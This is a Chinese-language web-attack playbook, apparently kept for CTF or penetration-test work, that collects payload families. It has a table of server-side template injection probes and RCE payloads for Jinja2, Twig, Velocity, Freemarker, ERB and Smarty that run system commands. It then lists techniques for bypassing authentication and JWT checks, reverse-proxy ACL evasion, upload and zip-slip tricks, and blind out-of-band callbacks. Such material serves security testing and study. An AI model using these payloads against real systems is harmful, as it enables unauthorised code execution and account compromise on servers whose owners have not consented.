# Web Playbook —— Payload 家族与模式库

> 来源:实战复盘。教训:模板引擎 payload 不在武器库 → 现场搜 writeup。
> 本文件持续回填各家族头部 payload,开题先查表。

## 1. 模板注入(SSTI)—— 先指纹后 payload
指纹(`{{7*7}}`/`${7*7}`/`<%= 7*7 %>`/`#set($x=7*7)$x` 回显差异)
→ 引擎 → 查下表(空缺即回填目标):

| 引擎 | 探测 | RCE 头部 payload |
|---|---|---|
| Jinja2 | `{{7*7}}`→49 | `{{c.__init__.__globals__['os'].popen('id').read()}}` |
| Twig | `{{7*'7'}}`→49 | `_self.env.registerUndefinedFilterCallback("exec")` 系列 |
| Velocity | `#set($x=7*7)$x` | `#set($e="exp")$e.getClass().forName("java.lang.Runtime")` … getRuntime().exec;**注意 `#set` 后带空格的变体** |
| Freemarker | `${7*7}` | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| ERB(Ruby) | `<%= 7*7 %>` | `<%= system('id') %>` / `` <%= `id` %> `` |
| Smarty | `{7*7}` | `{system('id')}`(受 trust 限制) |
| Pebble/Jade/Nunjucks… | … | (回填) |

payload 家族要求:每引擎至少存"探测串 + RCE 头 + 已知变体坑"
(空格/大小写/引号转义),实测差异写注释。

## 2. 认证绕过模式
- PHP/JS 松散比较:传 JSON `true` 而非字符串命中 `==` 分支;
- 默认凭据 + 报错 oracle 探测(登录失败消息差异逐字段);
- OTP/多因子:字段缺失时的默认值、数组传参覆盖;
- JWT:alg 混淆(none/rs256→hs256)、双视图解析(头部/负载
  用不同解析器注册键)、`kid`/`jku`/`x5u` 注入、exp 类型混淆。

## 3. 路径与代理
- 反代归一化差异(编码/分号/双斜杠/大小写)绕路由 ACL;
- 裸奔内部端口直连(5000/8000/9001 类);api/options 等未鉴权
  端点泄露 secret/命令。

## 4. 反序列化/文件上传/RCE 杂项
- 上传:.htaccess/apjc、扩展名双写、Content-Type 欺骗、
  zip slip;
- Java:反序列化 gadget 头部(按版本回填);
- 已知 CVE 组件:先指纹版本再查本地 payload 表,禁止现场全网搜。

## 5. 纪律
- 每个 payload 打之前**本地 curl 复现环境差异**(Host/端口/路径);
- 回显型先验证探测串再上 RCE,盲型先搭外带回连或计时 oracle。
